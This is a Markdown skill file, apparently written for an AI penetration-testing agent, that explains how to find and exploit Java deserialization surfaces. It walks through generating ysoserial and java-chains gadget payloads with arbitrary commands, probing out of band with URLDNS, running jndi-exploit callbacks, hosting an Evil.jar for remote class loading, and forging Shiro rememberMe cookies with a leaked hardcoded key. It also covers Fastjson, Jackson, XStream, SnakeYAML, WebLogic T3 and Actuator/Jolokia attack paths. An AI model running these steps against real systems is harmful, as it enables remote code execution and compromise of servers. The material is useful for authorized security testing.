---
name: java-deserialization
description: Java deserialization and object-injection surfaces — native byte streams and gadget chains, JSON polymorphism (Fastjson/Jackson), XML/YAML (XStream/SnakeYAML), JNDI injection, Shiro/WebLogic/T3, and Spring Actuator/JMX config-plane paths.
---

# Java Deserialization

Java object injection arrives in many shapes. Only some need a gadget library and a `aced0005` byte stream; a fair share need neither. Identify which surface you actually have before reaching for `ysoserial` — firing a CommonsCollections payload at a Fastjson endpoint wastes rounds and produces false negatives.

```bash
SKILL_DIR="$(find /opt/suisei-skills ./skills -maxdepth 2 -name java-deserialization -type d 2>/dev/null | head -n 1)"
```

## 1. Which surface do you have

| Signal on the target | Surface | Go to |
|---|---|---|
| `aced0005` / `rO0AB` bytes in a body, cookie, or RMI/JRMP/T3 stream | native serialization | §2 |
| `{"@type":...}` / `{"@class":...}` / `autoType` in JSON | JSON polymorphism | §3 |
| XML or YAML body feeding a converter | XStream / SnakeYAML | §4 |
| a JNDI name or LDAP/RMI URL under your control | JNDI injection (no gadget needed) | §5 |
| `rememberMe=` cookie | Shiro | §6 |
| T3/IIOP port, `weblogic.rjvm` in errors | WebLogic | §6 |
| `/actuator/*`, `/jolokia`, JMX port open | config plane | §7 |

Confirm the shape mechanically rather than guessing: `base64 -d | xxd | head` for a suspected blob, `javaobj.loads()` to recover class names, `serdump -r p.bin` to dump a native stream. Format magic and entry-point signatures: `references/gadget-chains.md` §1.

## 2. Native serialization and gadget chains

Determine the classpath first — a chain only works if the library is loaded. Collect versions into `recon`:

- Version leaks — `/actuator/env`, `/actuator/beans`, stack traces, `Server`, `X-Powered-By`, `spring-boot-starter-*`.
- Known product defaults — `references/gadget-chains.md` §2 (CommonsCollections versions, Spring, Groovy, Hibernate, Shiro, Fastjson/Jackson).
- On a product/version hit, query `vollection` for a public deserialization CVE before crafting anything.

Generate — `java-chains` first (broader coverage, handles JDK modules), `ysoserial` as fallback:

```bash
java-chains ai bootstrap --execution local --json | jq '.presets[] | select(.name|test("CommonsCollections";"i"))'
java-chains generate preset --execution local --preset-id <id> --payload '<cmd>' --out ./artifacts/p.bin --json

ysoserial CommonsCollections6 'id' > ./artifacts/cc6.bin
ysoserial URLDNS 'http://<your-collab-or-own-ip>/probe' > ./artifacts/dns.bin   # OOB check when blind
xxd ./artifacts/cc6.bin | head -2   # must start with aced0005
```

`ysoserial`'s wrapper already sets the JDK 17 `--add-opens`; never call a bare `java -jar`.

Selection: command output visible → straight for a command chain; blind → `URLDNS`/`JRMPClient` against your own DNS/port first to prove deserialization happens, *then* switch. Modern JDKs break `CommonsCollections5`, `Vaadin1`, `MozillaRhino1` (`BadAttributeValueExpException.val` type change) and `Groovy1`/`JSON1` (removed internal APIs) — switch to `CommonsCollections6/7` / `CommonsBeanutils1` rather than retrying.

No usable library at all? A gadget chain cannot be invented, but §3, §5 and §7 often still reach code execution.

## 3. JSON polymorphism — Fastjson / Jackson

`{"@type":"..."}` (Fastjson) or a default-typed Jackson property tells the parser to instantiate an arbitrary class. This needs no `aced0005` and no gadget jar — the sink is the parser itself.

- **Fastjson** — `safeMode` off and a version before the relevant fix. Try `JdbcRowSetImpl` with a `dataSourceName` pointing at your LDAP/RMI server (§5), or `TemplatesImpl` with a base64 bytecode field. `autoType` support is a version question, so confirm it from `/actuator/env`, an error message, or the dependency version rather than brute-forcing payloads.
- **Jackson** — default typing enabled (`ObjectMapper.enableDefaultTyping`, `@JsonTypeInfo`). Look for a `["class.name", {...}]` array shape or a `@class` property. `TemplatesImpl` and JDK-only gadgets usually work without a third-party chain.

Both feed naturally into §5: the payload points at your LDAP/HTTP server, so command execution happens through JNDI rather than through a deserialization gadget.

## 4. XML / YAML converters

- **XStream** — a version before the type-allowlist. A crafted XML names the class directly (`<java.util.PriorityQueue>` wrapping a `TemplatesImpl`, or a `ProcessBuilder` tree). Confirm the version from the dependency list.
- **SnakeYAML** — `new Yaml()` without a `Constructor` argument will instantiate arbitrary types from tags such as `!!javax.script.ScriptEngineManager`. `Yaml.load` on untrusted input is the bug; a restricted constructor is the fix.
- **XMLDecoder / Digester / Castor** — older, but still present in appliances. `java.beans.XMLDecoder` will call arbitrary setters from `<void method="...">`.

These need no gadget library, so they remain viable when §2 is dead.

## 5. JNDI injection

If any input reaches a `lookup()` — a done question when you control the URL in §3's `dataSourceName`. No gadget on the target is required: the target fetches your `Reference` and instantiates the factory you name.

1. Fastest: `jndi-exploit -C '<cmd>' -A <own-ip>` prints `rmi://` and `ldap://` links; deliver each.
2. Custom (TLS, specific factory, referral, serialized data): `scripts/jndi_ref_probe.py` (`--mode reference|serialized|referral`, `--tls`).
3. Self-hosted class: `javac Evil.java && jar cf evil.jar Evil.class`, `python3 -m http.server 8000`, `--codebase http://<ip>:8000/`.
4. Verify: a Bind/Search arriving in the probe log is the hit; iterate the factory from the error (`ClassNotFoundException`, `NamingException`).

Never hand-roll ASN.1 BER. Scaffolding per mode: `references/gadget-chains.md` §7.

Higher JDKs gate this: `com.sun.jndi.ldap.object.trustURLCodebase=false` by default from 8u191/11.0.1 blocks remote class loading — fall back to a local `BeanFactory`/`ELProcessor` in the target's own classpath, or use the `serialized` mode with a gadget from §2.

## 6. Shiro and WebLogic

- **Shiro** — `rememberMe=<base64>` is AES-encrypted with a hardcoded key (`kPH+bIxk5D2deZiIxcaaaA==` and its many leaked siblings). Decrypt, swap in a §2 chain, re-encrypt. A key mismatch shows as a padding error rather than a deserialization error.
- **WebLogic** — T3/IIOP accepts a serialized object before authentication. `rmg`-style tooling or a T3-specific exploit, usually ending in a JRMP callback to `JRMPListener`, which sidesteps the target's classpath entirely.

## 7. Config plane — Actuator, JMX, Jolokia

Not deserialization in the byte-stream sense, but the same outcome (code execution via an object the application instantiates for you) and frequently the only viable path.

- **Actuator** — `/actuator/env` + `/actuator/refresh` to set a property, `/actuator/health` and `/actuator/beans` to enumerate. Property writes reach log paths, datasource URLs, or `spring.cloud.*` SPI.
- **Jolokia / JMX** — `list` to enumerate MBeans, then drive a settable attribute or a `create`/`invoke` operation. Read-only enumeration first.
- Isolation and reachability preconditions — do not register a Context or reload config that carries the control plane itself: `references/jmx-mbean-jndi.md`.

## 8. Record

- Hit → `deser/<component>`: which surface (§2–§7), chain or class name, target dependency versions, byte-stream origin, and the evidence.
- Failure → `negative/deser/<component>` naming what was actually missing: the absent library for §2, `safeMode` on for Fastjson, `trustURLCodebase=false` for §5, Actuator endpoints unmapped for §7. "No chain worked" without that list cannot be acted on later, and does not rule out the other surfaces.
